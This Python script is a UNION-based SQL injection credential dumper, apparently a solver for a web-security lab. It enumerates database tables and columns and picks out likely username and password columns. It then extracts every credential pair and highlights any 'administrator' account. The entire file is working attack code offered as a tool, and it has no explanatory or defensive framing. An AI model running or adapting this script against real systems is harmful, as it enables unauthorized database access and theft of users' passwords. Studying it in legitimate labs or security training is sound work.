#!/usr/bin/env python3
from lib.sqli import union


def harvest(u: union.Union):
    tables = u.rows("table_name", u.dialect.tables_table)
    fallback = None
    for table in union.ranked(tables, "users"):
        where = f" WHERE table_name='{table}'"
        cnames = u.rows("column_name", u.dialect.columns_table, where)
        user_cols = union.ranked(cnames, "username") or union.ranked(cnames, "user")
        pass_cols = union.ranked(cnames, "password") or union.ranked(cnames, "pass")
        for user_col in user_cols:
            for pass_col in pass_cols:
                pair = u.dialect.concat(user_col, f"'{union.SEP}'", pass_col)
                creds = [r.split(union.SEP, 1) for r in u.rows(pair, table) if union.SEP in r]
                if not creds:
                    continue
                result = (table, user_col, pass_col, creds)
                if any(name.lower() == "administrator" for name, _ in creds):
                    return result
                fallback = fallback or result
    return fallback


def work(u: union.Union) -> bool:
    if u.dialect.tables_table is None:
        return False
    found = harvest(u)
    if not found:
        return False
    table, user_col, pass_col, creds = found
    union.report(u)
    print("users table:", table)
    print("columns:", user_col, "/", pass_col)
    for name, pw in creds:
        tag = "  <-- administrator" if name.lower() == "administrator" else ""
        print(f"  {name} : {pw}{tag}")
    return True


def main() -> None:
    args = union.arg_parser().parse_args()
    union.solve(args, work)


if __name__ == "__main__":
    main()
